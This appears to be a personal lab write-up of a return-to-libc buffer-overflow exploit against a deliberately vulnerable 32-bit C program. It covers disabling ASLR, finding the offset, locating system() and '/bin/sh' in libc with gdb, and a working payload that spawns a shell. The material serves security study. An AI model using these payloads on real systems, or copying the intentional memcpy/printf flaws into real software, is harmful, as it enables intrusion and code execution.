
### 0. Address Space Layout Randomization (ASLR)                                                                                                           
`┌──(kali㉿kali)-[~]`<br>
`└─$ cat /proc/sys/kernel/randomize_va_space `<br>              
2<br>
`┌──(kali㉿kali)-[~]<br>`
`└─$ sudo bash -c "echo 0 > /proc/sys/kernel/randomize_va_space"`<br>
`┌──(kali㉿kali)-[~]`<br>
`└─$ echo 0 | sudo tee  /proc/sys/kernel/randomize_va_space `<br>

### 1. source code
`#include <stdio.h>`<br>
<br>
`int main(int argc, char *argv[])`<br>
`{`<br>
    `char buf[8];`<br>
    `memcpy(buf, argv[1], strlen(argv[1]));`<br>
    `printf(buf);`<br>
`}`<br>
#### 1.1 compile
`┌──(kali㉿kali)-[~/ret2libs]`<br>
`└─$ cc -m32 vulnerable.c -mpreferred-stack-boundary=2 -o vulnerable`<br>
#### 1.2 offset
`┌──(kali㉿kali)-[~/ret2libs]`<br>
`└─$ ./vulnerable `cyclic 20``<br>
`zsh: segmentation fault  ./vulnerable `cyclic 20``<br>
`┌──(kali㉿kali)-[~/ret2libs]`<br>
`└─$ sudo dmesg`<br>
`[92044.869694] vulnerable[766599]: segfault at 61616165 ip 0000000061616165 sp 00000000ffffd040 error 14 in libc.so.6[f7c00000+22000] likely on CPU 1 (core 1, socket 0)` <br>                                                 `
`[92044.869739] Code: Unable to access opcode bytes at 0x6161613b.`<br>

`┌──(kali㉿kali)-[~/ret2libs]`<br>
`└─$ cyclic -l 0x61616165    `<br>
`16`   <br>                                                                                                 

### 2. gdb
┌──(kali㉿kali)-[~/ret2libs]<br>
└─$ gdb vulnerable anything<br>

gdb-peda$ checksec<br>
CANARY    : disabled<br>
FORTIFY   : disabled<br>
NX        : ENABLED<br>
PIE       : ENABLED<br>
RELRO     : Partial<br>

gdb-peda$ b main<br>
Breakpoint 1 at 0x11b<br>
gdb-peda$ r<br>

### 3. find system() & exit()
gdb-peda$ p system<br>
$1 = {<text variable, no debug info>} 0xf7c4c7b0 <system><br>
gdb-peda$ p exit<br>
$2 = {<text variable, no debug info>} 0xf7c3bc40 <exit><br>
gdb-peda$ <br>

### 4. find /bin/sh inside libc
gdb-peda$ info proc map<br>
process 655537<br>
Mapped address spaces:<br>

        Start Addr   End Addr       Size     Offset  Perms   objfile
        0x56555000 0x56556000     0x1000        0x0  r--p   /home/kali/ret2libs/vulnerable
        0x56556000 0x56557000     0x1000     0x1000  r-xp   /home/kali/ret2libs/vulnerable
        0x56557000 0x56558000     0x1000     0x2000  r--p   /home/kali/ret2libs/vulnerable
        0x56558000 0x56559000     0x1000     0x2000  r--p   /home/kali/ret2libs/vulnerable
        0x56559000 0x5655a000     0x1000     0x3000  rw-p   /home/kali/ret2libs/vulnerable
        0xf7c00000 0xf7c22000    0x22000        0x0  r--p   /usr/lib32/libc.so.6
        0xf7c22000 0xf7d9b000   0x179000    0x22000  r-xp   /usr/lib32/libc.so.6
        0xf7d9b000 0xf7e1b000    0x80000   0x19b000  r--p   /usr/lib32/libc.so.6
        0xf7e1b000 0xf7e1d000     0x2000   0x21b000  r--p   /usr/lib32/libc.so.6
        0xf7e1d000 0xf7e1e000     0x1000   0x21d000  rw-p   /usr/lib32/libc.so.6
        0xf7e1e000 0xf7e28000     0xa000        0x0  rw-p   
        0xf7fc1000 0xf7fc3000     0x2000        0x0  rw-p   
        0xf7fc3000 0xf7fc7000     0x4000        0x0  r--p   [vvar]
        0xf7fc7000 0xf7fc9000     0x2000        0x0  r-xp   [vdso]
        0xf7fc9000 0xf7fca000     0x1000        0x0  r--p   /usr/lib32/ld-linux.so.2
        0xf7fca000 0xf7fed000    0x23000     0x1000  r-xp   /usr/lib32/ld-linux.so.2
        0xf7fed000 0xf7ffb000     0xe000    0x24000  r--p   /usr/lib32/ld-linux.so.2
        0xf7ffb000 0xf7ffd000     0x2000    0x31000  r--p   /usr/lib32/ld-linux.so.2
        0xf7ffd000 0xf7ffe000     0x1000    0x33000  rw-p   /usr/lib32/ld-linux.so.2
        0xf
    libc.so.6 inside the vulnerable program starts at 0xf7c00000
	
### 5.  find the offset of string /bin/sh relative to the start of the libc binary:
┌──(kali㉿kali)-[~]<br>
└─$ strings -a -t x /usr/lib32/libc.so.6 | grep "/bin/sh"<br>

 1b5faa /bin/sh<br>
 
 in vulnerable program, at address 0xF7DB5FAA (0xf7c00000 + 1b5faa), check out:<br>

gdb-peda$ x/s 0xf7db5faa<br>
0xf7db5faa:     "/bin/sh"<br>

gdb-peda$ find "/bin/sh"<br>
Searching for '/bin/sh' in: None ranges<br>
Found 1 results, display max 1 items:<br>
libc.so.6 : 0xf7db5faa ("/bin/sh")<br>
<br>
### 6. Exploiting

payload = A*16 + address of system() + return address for system() + address of "/bin/sh"<br>

### 7. run in gdb
r `python2 -c 'print("A"*16 + "\xb0\xc7\xc4\xf7" + "\x40\xbc\xc3\xf7" + "\xaa\x5f\xdb\xf7")'`<br>
gdb-peda$ c<br>
Continuing.<br>
[Attaching after Thread 0xf7fc2540 (LWP 725781) vfork to child process 726154]<br>
[New inferior 2 (process 726154)]<br>
[Thread debugging using libthread_db enabled]<br>
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".<br>
[Detaching vfork parent process 725781 after child exec]<br>
[Inferior 1 (process 725781) detached]<br>
process 726154 is executing new program: /usr/bin/dash<br>
Error in re-setting breakpoint 1: Function "main" not defined.<br>
[Thread debugging using libthread_db enabled]<br>
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".<br>
[Attaching after Thread 0x7ffff7dc9740 (LWP 726154) vfork to child process 726175]<br>
[New inferior 3 (process 726175)]<br>
[Thread debugging using libthread_db enabled]<br>
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".<br>
[Detaching vfork parent process 726154 after child exec]<br>
[Inferior 2 (process 726154) detached]<br>
process 726175 is executing new program: /usr/bin/dash<br>
[Thread debugging using libthread_db enabled]<br>
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".<br>
$ <br>

### 8. in cmd
`./vulnerable `python2 -c 'print("A"*16 + "\xb0\xc7\xc4\xf7" + "\x40\xbc\xc3\xf7" + "\xaa\x5f\xdb\xf7")'``<br>

`┌──(kali㉿kali)-[~/ret2libs]`<br>
`└─$ ./vulnerable `python2 -c 'print("A"*16 + "\xb0\xc7\xc4\xf7" + "\x40\xbc\xc3\xf7" + "\xaa\x5f\xdb\xf7")'``<br>
`$ id`<br>
`uid=1000(kali) gid=1000(kali)<br> groups=1000(kali),4(adm),20(dialout),24(cdrom),25(floppy),27(sudo),29(audio),30(dip),44(video),46(plugdev),100(users),106(netdev),111(bluetooth),115(scanner),138(wireshark),141(kaboxer),142(vboxsf)`<br>
`$ `<br>

`./vulnerable `python -c 'import sys; sys.stdout.buffer.write(b"A"*16 + b"\xb0\xc7\xc4\xf7" + b"\x40\xbc\xc3\xf7" + b"\xaa\x5f\xdb\xf7")'``<br>
`┌──(kali㉿kali)-[~/ret2libs]`<br>
`└─$ ./vulnerable `python -c 'import sys; sys.stdout.buffer.write(b"A"*16 + b"\xb0\xc7\xc4\xf7" + b"\x40\xbc\xc3\xf7" + b"\xaa\x5f\xdb\xf7")'`  `
`$ `<br>

https://www.ired.team/offensive-security/code-injection-process-injection/binary-exploitation/return-to-libc-ret2libc